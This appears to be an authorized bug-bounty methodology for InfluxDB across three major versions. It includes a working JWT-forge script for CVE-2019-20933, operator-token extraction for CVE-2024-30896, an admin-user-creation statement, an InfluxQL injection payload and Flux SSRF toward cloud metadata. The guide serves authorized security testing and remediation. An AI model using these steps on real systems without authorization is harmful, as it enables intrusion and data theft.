---
technology: InfluxDB
kind: bug-bounty-methodology
audience: ai-agent
status: upstream-only
family: databases
version: "1.1"
source: "upstream-only; zero corpus evidence by design (owner-approved new-unit wave 2026-11-13) — CVE-2019-20933 (< 1.7.6 / patched 1.7.6) verified against GHSA-2rmp-fw5r-j5qv + upstream issue 12927; CVE-2024-30896 (OSS 2.x ≤ 2.7.11, default-org authorization listing) verified against the Wiz advisory and upstream issue 24797; endpoints per docs.influxdata.com HTTP API + rewritten from HackTricks (src/network-services-pentesting/8086-pentesting-influxdb.md), CC BY-NC 4.0, accessed 2026-11-13. Enrichment 2026-12-02: CVE-2024-30896 fix confirmed 2.8.0 (supplier statement via OSV; CVSS 9.1 PR:H S:C, CWE-922); InfluxDB 3 Core/Enterprise era (port 8181, apiv3_ tokens, /api/v3/query_sql, --without-auth / --disable-authz), the 2.10 `hardening-enabled` SSRF control, and the v1/v2 /debug/* endpoints added from docs.influxdata.com."
provenance: "hybrid: corpus-grounded (1 ledger rows, internal coverage ledger) + HackTricks enrichment 2026-11-13; expanded to the FastAPI methodology standard 2026-12-02 against primary sources (docs.influxdata.com v1/v2/v3 API, enable-hardening, config-options; GHSA-2rmp-fw5r-j5qv; OSV/Red Hat CVE-2024-30896) — see References. No prior claim was contradicted; InfluxDB 3 era and the Flux-SSRF hardening control are net-new. Credit in source line."
last-refresh: 2026-12-02
---

Companion overview: [[influxdb]] — the human-facing introduction.

**In scope:** the InfluxDB HTTP service across three eras — **1.x** (InfluxQL on `/query` and `/write`, port 8086), **2.x** (Flux/InfluxQL on `/api/v2/*`, token auth, port 8086), and **3.x Core/Enterprise** (SQL + InfluxQL on `/api/v3/*`, `apiv3_` tokens, port 8181) — plus the Flux/InfluxQL query languages, the debug/metrics endpoints, and the injection-adjacent surface where an application splices user input into a query.

**Out of scope:** Telegraf, Kapacitor, Chronograf, and Grafana as products (they are separate units — see [[grafana]]); InfluxDB Cloud's control plane. This methodology is the database on the wire.

**Audience:** bug-bounty hunters and red teamers operating under written authorization, and the AI agents assisting them. Every technique below is single-request and low-volume unless a step is explicitly marked state-changing; respect the program's rules of engagement, and never run the escalation steps (user creation, token enumeration that writes, destructive InfluxQL) outside an authorized lab or an engagement that permits them. Every example uses RFC 5737 / `example.com` placeholders.

---

## Where the money is (triage priority)

Work these in order on a fresh target. The version oracle in Phase 0 tells you which rows are even in play.

| Priority | Class | Typical InfluxDB shape | Typical severity |
|---|---|---|---|
| 1 | **Authentication disabled (1.x)** | `SHOW DATABASES` returns data with no credentials — world-readable, often world-*writable* | High–Critical |
| 2 | **CVE-2019-20933** — JWT forge | 1.x < 1.7.6 **and** empty JWT shared secret → forge an admin token | Critical |
| 3 | **CVE-2024-30896** — operator-token listing | OSS 2.x ≤ 2.7.11, any token with read on the default org's authorizations → the instance operator token | Critical |
| 4 | **Leaked token reuse (2.x / 3.x)** | A token from logs/CI/config/backups → full read or write across buckets | High–Critical |
| 5 | **App-level query injection** | User input spliced into an InfluxQL `q=` or a Flux script under the app's own rights | High |
| 6 | **Flux SSRF** (2.x) | `http.post`/`sql.from`/`from(url:)` reaching `169.254.169.254`/internal hosts when `hardening-enabled` is off | High |
| 7 | **Sensitive values in tags/fields** | Secrets, hostnames, user identifiers written into telemetry someone can now read | Medium–High |
| 8 | **Unauthenticated debug/metrics** | `/debug/vars`, `/debug/pprof`, `/metrics`, `/debug/requests` exposed | Low–Medium |
| 9 | **v3 auth weakened** | `--without-auth`, or `--disable-authz` opening `health`/`ping`/`metrics` | Medium–High |

Phases 0–1 build your target map; Phases 2, 5, 8 are where the payouts cluster; the rest round out coverage.

---

## Phase 0 — Fingerprint (one request each)

Goal: name the exact build, pick the era, and record the baseline responses you will diff against later.

```bash
nmap -p8086,8181 -sV 198.51.100.10
curl -si http://198.51.100.10:8086/ping    # 1.x: 204 + X-Influxdb-Version / X-Influxdb-Build
curl -s  http://198.51.100.10:8086/health | jq .   # 2.x (+1.8 compat): JSON version/status
curl -si http://198.51.100.10:8181/health          # 3.x Core/Enterprise listens on 8181 by default
```

Expected signals and what they mean:

- `HTTP/1.1 204 No Content` with `X-Influxdb-Version: 1.8.10` and `X-Influxdb-Build: OSS` on `/ping` ⇒ **1.x era** (or 1.8 compat). The build string distinguishes `OSS` from `ENT` (Enterprise).
- `{"name":"influxdb","version":"v2.7.11","status":"pass"}` on `/health` ⇒ **2.x era**. (`/ping` on 2.x returns `204` with a version header too, but `/health`'s JSON is richer.)
- `/health` answering on **8181** ⇒ **3.x Core/Enterprise**. Note that 3.x Core requires auth on `/health` by default, so a `401` there is itself an era tell.

Exposed instances often also serve `/metrics` (Prometheus-style). Version decides the era: **< 1.7.6 → Phase 2 candidate**; 1.7.6–1.8.x → Phase 1/2 with backport awareness; 2.x → Phase 4; 3.x → Phase 8.

**Decision point.** A banner alone proves nothing about patch state — distros backport, and Enterprise/Cloud track different numbers. Record the `X-Influxdb-Version`/`/health` `version` verbatim; it is both your era selector and the field a triager will check against the CVE table.

**Evidence to capture:** the full response headers of `/ping` and the `/health` JSON body, timestamped. These are your fingerprint of record and the diff baseline for every later probe.

---

## Phase 1 — v1 unauthenticated sweep

Goal: settle the first-class hypothesis on a 1.x target — *is authentication even enabled?* One `SHOW DATABASES` answers it.

InfluxQL over the HTTP API; every statement is a `q=` parameter:

```bash
q() { curl -sG "http://198.51.100.10:8086/query" "$@"; }
q --data-urlencode 'q=SHOW DATABASES'
q --data-urlencode 'db=telegraf' --data-urlencode 'q=SHOW RETENTION POLICIES ON telegraf'
q --data-urlencode 'q=SHOW USERS'                                   # auth-off oracle
q --data-urlencode 'db=telegraf' --data-urlencode 'q=SHOW MEASUREMENTS'
q --data-urlencode 'db=telegraf' --data-urlencode 'q=SHOW FIELD KEYS'
q --data-urlencode 'db=telegraf' --data-urlencode 'epoch=ns' \
  --data-urlencode 'q=SELECT * FROM "cpu" LIMIT 5' | jq .
```

**Decision point.** `{"results":[{"error":"unable to parse authentication credentials"}]}` = auth enforced → go to Phase 2. A normal `{"results":[{"series":[...]}]}` with database names means **auth is off**: dump as above. Note that measurement names require double quotes in the `SELECT` form (`FROM "cpu"`, not `FROM cpu`).

Interpret the data like an operator: `telegraf`/`_internal` measurements (cpu, disk, mem, kernel, system...) map the estate host-by-host; check field keys for anything that is not hardware counters — tags and fields occasionally carry identifiers and secrets.

### 1.1 Debug and diagnostic endpoints (1.x and 2.x)

Go's HTTP servers expose diagnostics, and InfluxDB inherits them. On an auth-off or mis-scoped instance these are free intelligence:

```bash
curl -s http://198.51.100.10:8086/debug/vars | jq '.influxdb // keys'   # expvar — roughly the _internal DB in JSON
curl -s 'http://198.51.100.10:8086/debug/requests'                       # active requests grouped by user + source IP
curl -s -o pprof.tgz 'http://198.51.100.10:8086/debug/pprof/all'         # full Go profile archive (goroutine, heap, cpu)
curl -s http://198.51.100.10:8086/metrics                                # Prometheus metrics (often unauthenticated)
```

`/debug/vars` discloses the build, database list, measurement cardinality, and per-query statistics without a single InfluxQL statement; `/debug/requests` leaks active usernames and client IPs. On 2.x these live under token auth by default, but an operator who disabled it (or a reverse proxy that forwards `/debug/*` unguarded) re-exposes them.

### 1.2 State-changing escalation (authorized labs only)

With auth off, a single statement promotes you — **this writes state; run it only where the engagement allows it:**

```bash
curl -sG "http://198.51.100.10:8086/query" \
  --data-urlencode "q=CREATE USER auditor WITH PASSWORD '<PASSWORD>' WITH ALL PRIVILEGES"
```

**Scope discipline.** Prove read first; do not create users, drop databases, or write points to demonstrate "write access" on a production target. A single `SHOW DATABASES` plus one `SELECT ... LIMIT 5` is a complete read PoC. If the program requires proof of write, prefer writing one point to a disposable measurement you create (`__pentest_canary`) and deleting it, over anything touching real data — and only with explicit permission.

**Evidence to capture:** the exact `q=` sent, the verbatim JSON result (redact live secret values — screenshot the key, not the credential), and the version header from Phase 0 so the finding is self-contained.

---

## Phase 2 — CVE-2019-20933: empty-shared-secret JWT forge (1.x < 1.7.6)

**Preconditions (both required):** HTTP auth enabled **AND** the JWT shared secret left empty (the misconfiguration; upstream issue 12927). CVSS 9.8, CWE-287; the bug lives in the `authenticate` function in `services/httpd/handler.go`, which verifies HS256 tokens against the configured `[http] shared-secret` — empty by default. A JWT signed with an empty secret claiming any username therefore authenticates, admin included.

Verify the build and the auth configuration before claiming: downstream packages may carry a backport, and a banner alone proves nothing. Confirm auth is on (Phase 1 returned the credentials error) and the version is < 1.7.6.

```python
# forge: HS256 with an EMPTY key, admin claim — python3, no deps
import hmac, hashlib, base64, time, json
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=')
head  = b64u(json.dumps({"alg":"HS256","typ":"JWT"}).encode())
claim = b64u(json.dumps({"username":"admin","exp":int(time.time())+600}).encode())
sig   = b64u(hmac.new(b"", head + b"." + claim, hashlib.sha256).digest())
print((head + b"." + claim + b"." + sig).decode())
```

```bash
curl -sG -H "Authorization: Bearer <FORGED_JWT>" "http://198.51.100.10:8086/query" \
  --data-urlencode 'q=SHOW USERS'
```

**Decision point.** If `SHOW USERS` now returns the user table where the unauthenticated request got `unable to parse authentication credentials`, the forge works and the finding is confirmed — the diff between the two responses *is* the proof. If it still errors, the shared secret is non-empty (the common case on a patched or properly-configured host): the version may be vulnerable but the misconfiguration gate is closed — report nothing.

Public PoC tooling automates the forge and the post-auth dump (`LorenzoTullini/InfluxDB-Exploit-CVE-2019-20933`). Data that looks like account credentials inside a measurement is telemetry someone wrote — verify ownership/validity separately before treating it as an account transition.

### 2.1 The configuration that is and is not vulnerable

```ini
# VULNERABLE — auth on, but the JWT shared secret is empty: any forged admin token validates
[http]
  auth-enabled = true
  shared-secret = ""          # the gate. HS256 verifies against b"" → forgeable

# SECURE — a long random shared secret; forged tokens fail signature verification
[http]
  auth-enabled = true
  shared-secret = "<32+ bytes of CSPRNG output>"
```

The upstream fix (1.7.6) rejects tokens when the shared secret is empty rather than validating against it; on an unpatched build the only thing standing between the attacker and admin is a non-empty secret.

**Evidence to capture:** the forged token's header+claim (decoded, so the triager sees the `admin` username and `exp`), the unauthenticated-vs-forged response diff, and the version string. Do not include a working admin token in a report body — show it is forgeable, then rotate your test token.

---

## Phase 3 — v1 CLI alternative

`influx -host 198.51.100.10 -port 8086` (same API, friendlier REPL); `use _internal` is the every-deployment database. With auth on: `influx -username influx -password '<PASSWORD>'`.

The CLI is convenience, not authority: it speaks the same HTTP API, so anything the REPL blocks (a prompt for credentials, a parse quirk) can be reproduced and bypassed with the raw `curl` of Phase 1. When the CLI refuses, confirm via the HTTP API before concluding the server enforced anything — the shell may simply be refusing to send a request the server would have answered.

---

## Phase 4 — 2.x token era

Goal: with a token in hand (or found), enumerate orgs/buckets/authorizations and read data; without one, enumerate the token *channels* the app accepts.

`Authorization: Token <value>` (exact form matters — the word `Token`, not `Bearer`, on 2.x) on the same 8086. Token sources: logs, configs, CI variables, backups, dashboards, mobile apps, frontend JS. Sweep:

```bash
H='-H Authorization: Token <TOKEN>'
curl -s http://198.51.100.10:8086/health | jq .
curl -s $H http://198.51.100.10:8086/api/v2/organizations | jq .
curl -s $H 'http://198.51.100.10:8086/api/v2/buckets?limit=100' | jq .
curl -s $H "http://198.51.100.10:8086/api/v2/authorizations?orgID=<ORG_ID>" | jq .
curl -s $H -H 'Accept: application/csv' -H 'Content-Type: application/vnd.flux' \
  -X POST http://198.51.100.10:8086/api/v2/query \
  --data 'from(bucket:"telegraf") |> range(start:-1h) |> limit(n:5)'
```

**Decision point.** `401 {"code":"unauthorized","message":"unauthorized access"}` = the token is invalid or lacks the org; a `200` listing organizations means the token is live — note its scope (the `/api/v2/authorizations` response shows each token's `permissions[]`). A token that can read `authorizations` in the **default org** is your bridge to Phase 5.

1.8+ servers also accept selected `/api/v2/*` endpoints (`/api/v2/query`, `/api/v2/write`, `/health`) — try v2 shapes against v1 banners.

### 4.1 Token-channel enumeration (no valid token required)

Before testing a token's power, map where the server will accept one — each accepted channel is attack surface, and a dual cookie/query acceptance re-opens CSRF on an otherwise header-only API. Replay one known value across channels and watch for a `200`:

```bash
# header form (canonical)
curl -s -H 'Authorization: Token <TOKEN>' http://198.51.100.10:8086/api/v2/buckets
# query-string form (v1 compat): token as the `p` parameter, `u` ignored
curl -sG 'http://198.51.100.10:8086/query' --data-urlencode 'p=<TOKEN>' \
  --data-urlencode 'db=telegraf' --data-urlencode 'q=SHOW MEASUREMENTS'
```

A token that works as a `?p=` query parameter lands in proxy logs, browser history, and `Referer` headers — its *acceptance on that channel* is reportable even when every token is legitimate.

**Evidence to capture:** the token's scope from `/api/v2/authorizations` (redact the token value, keep the `permissions[]` and `orgID`), the org/bucket listing, and one bounded Flux read (`limit(n:5)`). Report the leak source too — "token found in `https://app.example.com/main.js`" is what makes it a finding rather than a given.

---

## Phase 5 — CVE-2024-30896: operator token via default-org listing (OSS 2.x ≤ 2.7.11)

**Preconditions:** a valid token whose grants include the **authorization resource of the default organization** (an allAccess token created in the default org qualifies; the setup operator token lives there by default). CVSS 9.1 (`AV:N/AC:L/PR:H/UI:N/S:C/C:H/I:H/A:H` — note **PR:H**, so you need a valid scoped token first), CWE-922 (insecure storage of sensitive information). Such a token can list ALL authorizations in that org — including the instance-wide **operator** token:

```bash
curl -s -H 'Authorization: Token <USER_TOKEN>' \
  'http://198.51.100.10:8086/api/v2/authorizations?orgID=<DEFAULT_ORG_ID>' | jq '.authorizations[] | select(.token)'
# entries where the token field is populated and permissions are instance-wide ⇒ operator
```

**Decision point.** If the response objects carry a populated `token` field (not just an `id`), the listing is leaking live token *material* — the entry with instance-wide `permissions[]` and no org restriction is the operator token. On a patched build (≥ 2.8.0) the `token` field is withheld from the listing, so you get IDs and permissions but not usable secrets.

(CLI equivalent `influx auth ls`; OSS 2.x only — 1.x, Enterprise, and Cloud are not affected. Fixed in **2.8.0** per the supplier; some distributions backported to a 2.7.x package, so gate on the behavior above, not only the number.) The operator token administers the whole instance across organizations: buckets, tokens, users, all data.

### 5.1 The design that leaks and the layout that does not

```text
# VULNERABLE org layout — non-operator users share the default org
default org:
  - operator token        (instance-wide: all orgs, all resources)
  - alice allAccess token (can read `authorizations` in this org → reads the operator token above)

# SAFER — the operator token's org holds nothing else; users live in their own orgs
_ops org:   operator token only, no human members
team-a org: alice allAccess token  (lists only team-a's authorizations)
```

Report the mitigation with the finding: upgrade to ≥ 2.8.0, **and** keep non-operator users out of whichever org holds the operator token. The CVE is the trigger; the shared-default-org design is the root cause the customer owns even after patching.

**Evidence to capture:** the listing request, and a redacted excerpt of the operator entry showing `permissions` are instance-wide *without* exposing the token string. Demonstrate the escalation with one read using a freshly-minted test token you control, not by wielding the operator token against real data.

---

## Phase 6 — Injection-adjacent query abuse (application level)

Goal: find where an application splices user input into a query it then runs under its own InfluxDB credentials. Validation is not sanitization — a value can be a perfectly valid string and still be a second statement at the parser.

- **InfluxQL**: the `/query` endpoint accepts semicolon-separated statement batches in one `q=`; applications that splice user input into query strings (time ranges, host filters, measurement names — the unquoted measurement is the classic seam) can be pushed into appending whole statements that execute under the application's own rights — including `CREATE USER ... WITH ALL PRIVILEGES` where that account is admin. Read scope widens the same way (`%' UNION-style` patterns are not the syntax here — InfluxQL injection is statement concatenation, so think "second statement", not SQL UNION).
- **Flux**: injection rewrites the script body, and Flux is a language with a stdlib, not just a filter — server-side functions can reach beyond the time-series store (e.g. `sql.from` with an attacker-shaped DSN against external databases; HTTP-facing helpers in experimental packages on newer builds). Scope any pivot claim to the deployed version's enabled stdlib before writing it up.
- Fingerprint the seam the same way as SQLi: quote-break on measurement/filter inputs, watch for InfluxDB parse errors in responses.

### 6.1 Code pairs — InfluxQL statement concatenation

```python
# VULNERABLE — user input becomes query structure; a second statement rides in
measurement = request.args["metric"]          # attacker: cpu"; CREATE USER evil WITH PASSWORD 'x' WITH ALL PRIVILEGES --
q = f'SELECT * FROM "{measurement}" WHERE time > now() - 1h'
influx.query(q)                                # runs under the app's admin-capable credential

# SECURE — the user chooses from a developer-owned allowlist; no user bytes reach the query string
ALLOWED = {"cpu", "mem", "disk"}
metric = request.args["metric"]
if metric not in ALLOWED:
    abort(422)
q = f'SELECT * FROM "{metric}" WHERE time > now() - 1h'
```

The parse error to watch for when probing (`error parsing query: found ...`) confirms your input reaches the parser; a successful second-statement effect (a new user appears in `SHOW USERS`) confirms execution. Demonstrate with a read-only second statement (`SHOW DATABASES`) before ever attempting a write — and only on authorized targets.

### 6.2 Code pairs — Flux script injection and SSRF

```python
# VULNERABLE — user host string concatenated into a Flux script that can also reach the network
host = request.args["host"]                    # attacker supplies a full Flux expression
flux = f'from(bucket:"telegraf") |> range(start:-1h) |> filter(fn:(r)=> r.host=="{host}")'
# a crafted `host` can close the string and append: |> yield() ... http.post(url:"http://169.254.169.254/...")

# SECURE — parameterize via Flux `params`/`extern`, never string-concatenate
# (InfluxDB supports injecting query parameters as a typed `extern` block rather than splicing text)
```

Flux's stdlib makes injection a pivot, not just a data read: `http.post()`, `from(url:)`, template fetching, and notification endpoints all make the *server* issue outbound requests — a classic SSRF primitive aimed at `169.254.169.254` (cloud metadata) or internal services.

**The mitigation gate to check:** InfluxDB OSS **2.10** added an optional `hardening-enabled` configuration option (CLI `--hardening-enabled`) that performs **private-IP validation** before those functions connect, rejecting URLs resolving into loopback (`127.0.0.0/8`, `::1/128`), RFC1918 (`10/8`, `172.16/12`, `192.168/16`), link-local (`169.254.0.0/16`, `fe80::/10`), and unique-local (`fc00::/7`) ranges. **It is off by default.** So on any 2.x instance where `hardening-enabled` is not set, a Flux query you can influence is a candidate SSRF — probe with a single request to an in-scope canary host and watch for the callback, never a port scan of the internal network.

**Evidence to capture:** the injected input, the response or out-of-band callback that proves the sink fired, and the InfluxDB version (the hardening control only exists from 2.10). For SSRF, one request to a collaborator host you control is the whole PoC — do not enumerate internal ranges.

---

## Phase 7 — Automation

Metasploit `auxiliary/scanner/http/influxdb_enum` covers the unauthenticated v1 sweep; the CVE phases above are two curl/python steps and stay more reliable than scanner output. Always confirm via the HTTP API even when the CLI blocks you.

Scope discipline for scanners: `influxdb_enum` issues real `SHOW` statements — point it at one authorized host, not a range, and never pair it with the write-capable modules on a production target. A scanner's "vulnerable" verdict is a hypothesis; the single-request manual confirmation in the relevant phase is the finding.

---

## Phase 8 — InfluxDB 3 (Core / Enterprise) era

Goal: InfluxDB 3 is a ground-up rewrite (SQL + InfluxQL over Apache DataFusion) with a new auth model, a new port, and a new token format — the 1.x/2.x muscle memory misfires here. Fingerprint it, then test the auth surface.

**What changed:**

- **Port 8181** by default (`--http-bind` / `INFLUXDB3_HTTP_BIND_ADDR`, default bind `0.0.0.0:8181` — all interfaces).
- **Token format** `apiv3_<...>`; **admin tokens** hold all permissions, **database/resource tokens** are scoped. ABAC model.
- **Auth schemes** accepted: `Authorization: Bearer <token>` (all endpoints), `Authorization: Token <token>` (v1/v2 compat), `Authorization: Basic <base64 user:token>` (v1 — the `username` is ignored, only the password/token checked), and the `?p=<token>` query parameter on v1 compat endpoints (`u` ignored).
- **Query endpoints:** `GET`/`POST /api/v3/query_sql` and `/api/v3/query_influxql` (`db` + `q` params); **write:** `POST /api/v3/write_lp`. v1 (`/query`, `/write`) and v2 (`/api/v2/write`) compatibility endpoints persist.

```bash
# fingerprint + authenticated SQL read
curl -si http://198.51.100.10:8181/health
curl -s 'http://198.51.100.10:8181/api/v3/query_sql?db=mydb&q=SELECT+1' \
  -H 'Authorization: Bearer apiv3_<TOKEN>'
# SQL introspection once a token works — DataFusion exposes information_schema
curl -sG 'http://198.51.100.10:8181/api/v3/query_sql' --data-urlencode 'db=mydb' \
  -H 'Authorization: Bearer apiv3_<TOKEN>' \
  --data-urlencode 'q=SELECT table_name FROM information_schema.tables'
```

### 8.1 The auth-weakening flags to look for

InfluxDB 3 runs auth-on by default (Core requires a token even on `/health`), but two server flags undo that:

- **`--without-auth`** — "Disables authentication for all server actions (CLI commands and API requests). The server processes all requests without requiring tokens." An instance started this way is a Phase 1-style open database on 8181: a `200` from `/api/v3/query_sql` with **no** `Authorization` header confirms it.
- **`--disable-authz health,ping,metrics`** — selectively drops authz on those three resources (only `health`, `ping`, `metrics` are valid values). Unauthenticated `/metrics` on a v3 target is this flag, not a bug — report it as a misconfiguration with the exact remediation (drop the flag).

```bash
# Is auth disabled entirely? (no Authorization header)
curl -s -o /dev/null -w '%{http_code}\n' 'http://198.51.100.10:8181/api/v3/query_sql?db=mydb&q=SELECT+1'
# -> 200 ⇒ --without-auth. 401 ⇒ auth enforced (expected).
# Is metrics open while the API is closed?
curl -s -o /dev/null -w 'metrics:%{http_code}\n' http://198.51.100.10:8181/metrics
```

### 8.2 SQL injection on v3

Because v3 speaks real SQL (DataFusion), the application-level injection class of Phase 6 becomes classic SQLi: user input spliced into a `query_sql` string can read `information_schema`, other tables, and system views. The same allowlist / parameterization remediation applies; the probe is the familiar quote-break watching for a DataFusion parse error (`SQL error: ...`).

**Evidence to capture:** the version from `/health` (the v3 era and build), the `%{http_code}` of the no-auth probe, and — if a token works — a single bounded `information_schema` read. The flags themselves are not observable from outside; infer them from behavior (`200` with no auth ⇒ `--without-auth`; open `/metrics` with closed API ⇒ `--disable-authz`) and say so as an inference in the report.

---

## CVE quick table (verified)

Weighted to what defines a live technique; older entries get one line of context. Gate on the *behavior*, not the banner — distros backport.

| Era / component | CVE | What it gives you | Fixed |
|---|---|---|---|
| InfluxDB 1.x < 1.7.6 | **CVE-2019-20933** | Auth bypass: HS256 JWT verified against an **empty** `shared-secret` → forge an admin token (Phase 2). Precondition: auth on **and** secret empty. CVSS 9.8, CWE-287 | 1.7.6 |
| InfluxDB OSS 2.x ≤ 2.7.11 | **CVE-2024-30896** | Operator token stored under the default org; any token with read on that org's `authorizations` lists it → full instance admin (Phase 5). CVSS 9.1 (**PR:H**), CWE-922 | 2.8.0 |
| InfluxDB (config, not a CVE) | — | 1.x `auth-enabled = false`, or v3 `--without-auth` — open database by design/misconfig (Phases 1, 8) | n/a |
| InfluxDB (config, not a CVE) | — | 2.x `hardening-enabled` **off** (default) leaves Flux `http.post`/`from(url:)` as an SSRF sink (Phase 6.2). Control added in 2.10 | n/a |

Treat the 2026 distro-tracker entries for the InfluxDB package (Thrift decompression/infinite-loop CVEs such as CVE-2026-48586/-43871, and assorted `-r##` Wolfi/Minimos repackages) as **dependency noise**: they are bundled-library advisories reachable only in narrow configs, not live InfluxDB techniques — verify against an upstream advisory and a reachable path before reporting one. A widely-aggregated "InfluxDB XSS, CVE-2026-42506" claim mis-attributes a `golang.org/x/net/html` sanitizer bug (fixed in `x/net` 0.55.0) to InfluxDB — demand the primary advisory before you cite it.

---

## Coverage closeout — falsifiable claims

Know when you are done, and be able to defend it. Frame coverage as claims you actively tried to **disprove**; a claim you attacked and could not break is evidence, a checklist you ticked is not. For each, record the method, the request, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The database answers data queries with no credentials | `SHOW DATABASES` / `query_sql` returns `401`/auth error on 1.x, 2.x, and v3 (Phases 1, 8) |
| A forged empty-secret JWT authenticates (1.x) | forged-vs-unauth responses are identical errors — the secret is non-empty or the build is ≥ 1.7.6 (Phase 2) |
| A scoped token can read the instance operator token (2.x) | the `authorizations` listing withholds the `token` field, or the build is ≥ 2.8.0 (Phase 5) |
| A leaked/guessed token is live | every captured token value returns `401` across all accepted channels (Phase 4.1) |
| User input reaches the InfluxQL/Flux/SQL parser | no app parameter changes query structure; allowlists hold (Phases 6, 8.2) |
| A Flux query makes the server call internal hosts | `hardening-enabled` is on, or no influenced Flux path reaches a network sink (Phase 6.2) |
| Diagnostic surfaces hand over intelligence | `/debug/vars`, `/debug/pprof`, `/debug/requests`, `/metrics` are auth-gated (Phase 1.1, 8.1) |

The claim you can rarely close from outside: whether telemetry **contains** secrets (tags/fields carrying credentials or identifiers). You can show the data is readable; whether a given field is sensitive is the customer's data-classification call — name it as a question for them, not a proven exposure, unless a value is self-evidently a secret.

---

## Reporting for bug bounty

The report is the product. Structure every finding the same way:

1. **Title — impact first.** "Unauthenticated read and user-creation on InfluxDB 1.8 (`/query`, auth disabled)" beats "InfluxDB exposed". For the CVEs, name the precondition in the title ("empty JWT shared secret", "token readable in default org") so the triager sees you verified the gate.
2. **Preconditions.** The exact version, the auth state, and (for Phase 5) the token scope you started from — minimal privilege, nothing exotic.
3. **Steps / PoC.** Copy-pasteable `curl`/`python`, one request per step, the unauthenticated-vs-authenticated **diff** as the proof.
4. **Evidence.** Redacted response bodies or screenshots; never exfiltrate more telemetry than the proof needs; rotate or delete any test token/user you created; show that a secret is *forgeable/listable*, do not paste a live one.
5. **Remediation.** One paragraph, version-specific — the config pair from the relevant phase (set a non-empty `shared-secret`; upgrade to ≥ 2.8.0 and move users out of the operator org; turn on `hardening-enabled`; drop `--without-auth`).

Severity rules of thumb: unauthenticated read of telemetry — Medium–High (High when it maps the estate or carries secrets); unauthenticated write / user creation, JWT admin forge, operator-token disclosure — Critical; Flux SSRF to metadata — High; app-level query injection — High; exposed `/debug`/`/metrics` — Low–Medium. Map to the program's rubric.

---

## Appendix — tools in prose

curl and jq (the whole protocol across all three eras), the `influx` CLI (1.x shell and 2.x `influx auth ls`), the `influxdb3` CLI (v3 token and server management), Metasploit's `influxdb_enum` module for the unauthenticated v1 sweep, Python's `hmac`/`hashlib` for the empty-key JWT forge, and the public CVE PoC repos named above (`LorenzoTullini/InfluxDB-Exploit-CVE-2019-20933`; the CVE-2024-30896 operator-token PoC on Exploit-DB, EDB-ID 52142). A Burp/mitmproxy pass on an app that talks to InfluxDB is how you catch the Phase 6 injection seam and leaked tokens on the wire.

## References

- InfluxDB v1 HTTP API (query/write, `SHOW`) — https://docs.influxdata.com/influxdb/v1/tools/api/
- InfluxDB v1 debug endpoints (`/debug/vars`, `/debug/requests`, `/debug/pprof`) — https://docs.influxdata.com/influxdb/v1/api/debug/
- InfluxData blog, the `/debug/vars` endpoint — https://www.influxdata.com/blog/influxdb-debugvars-endpoint/
- InfluxDB v2 HTTP API (`/api/v2/*`, token auth) — https://docs.influxdata.com/influxdb/v2/api/
- InfluxDB v2 "Enable security features" / hardening (`hardening-enabled`, private-IP validation, affected Flux functions) — https://docs.influxdata.com/influxdb/v2/admin/security/enable-hardening/
- InfluxDB 3 Core authentication (token schemes, `p` param, Bearer/Token/Basic) — https://docs.influxdata.com/influxdb3/core/api/authentication/
- InfluxDB 3 Core configuration options (`--without-auth`, `--disable-authz`, `--http-bind`) — https://docs.influxdata.com/influxdb3/core/reference/config-options/
- InfluxDB 3 Core setup (default bind `0.0.0.0:8181`, admin token flow) — https://docs.influxdata.com/influxdb3/core/get-started/setup/
- GHSA-2rmp-fw5r-j5qv — CVE-2019-20933, InfluxDB JWT auth bypass, affected `< 1.7.6`, patched `1.7.6`, CVSS 9.8 — https://github.com/advisories/GHSA-2rmp-fw5r-j5qv
- OSV, CVE-2024-30896 — operator token under default org, affected OSS 2.x through 2.7.11, fixed 2.8.0, CVSS 9.1 — https://osv.dev/vulnerability/CVE-2024-30896
- Red Hat, CVE-2024-30896 — CVSS 9.1 vector, "poor design choice for access management" — https://access.redhat.com/security/cve/CVE-2024-30896
- Exploit-DB EDB-ID 52142 — InfluxDB OSS 2.7.11 operator-token privilege escalation PoC — https://www.exploit-db.com/exploits/52142
